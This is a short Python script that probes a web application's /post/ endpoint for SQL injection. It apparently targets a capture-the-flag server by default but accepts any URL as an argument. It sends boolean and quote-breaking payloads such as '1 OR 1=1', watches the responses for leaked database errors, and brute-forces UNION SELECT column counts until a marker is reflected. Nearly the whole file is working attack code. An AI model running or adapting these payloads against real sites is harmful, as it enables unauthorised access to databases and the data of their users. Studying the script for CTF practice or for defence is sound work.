#!/usr/bin/env python3
import sys
import re
import requests
from urllib.parse import quote

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://nhnc2.whale-tw.com:10008"

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0"})

def get(payload):
    url = BASE + "/post/" + quote(payload, safe="")
    r = s.get(url, timeout=8, allow_redirects=False)
    body = r.text
    title = re.search(r"<title>(.*?)</title>", body, re.I | re.S)
    title = title.group(1).strip() if title else ""
    print(f"[{r.status_code}] /post/{payload!r} len={len(body)} title={title!r}")
    if any(x in body.lower() for x in ["sql", "sqlite", "syntax", "database", "exception", "traceback"]):
        print("[!] possible SQL/error leak:")
        print(body[:1000])
    return r

print("[*] Baseline")
r1 = get("1")
r2 = get("2")
r0 = get("999999")

print("\n[*] Boolean/error probes")
tests = [
    "1 OR 1=1",
    "1 OR 1=2",
    "1 AND 1=1",
    "1 AND 1=2",
    "1' OR '1'='1'-- ",
    "1' OR '1'='2'-- ",
    "1) OR 1=1-- ",
    "1)) OR 1=1-- ",
    "-1 UNION SELECT NULL-- ",
]

for t in tests:
    get(t)

print("\n[*] UNION column count probe")

prefixes = [
    "-1 UNION SELECT ",
    "-1' UNION SELECT ",
    "1 UNION SELECT ",
    "1' UNION SELECT ",
]

comments = ["-- ", "/*"]

for pref in prefixes:
    for n in range(1, 12):
        cols = []
        for i in range(n):
            cols.append(f"'COL{i+1}_MARK'")
        for com in comments:
            payload = pref + ",".join(cols) + com
            r = get(payload)
            if "COL" in r.text:
                print("\n[+] UNION HIT")
                print("[+] payload:", payload)
                marks = re.findall(r"COL\d+_MARK", r.text)
                print("[+] reflected:", marks)
                print(r.text[:2000])
                sys.exit(0)

print("\n[-] No UNION marker reflected yet.")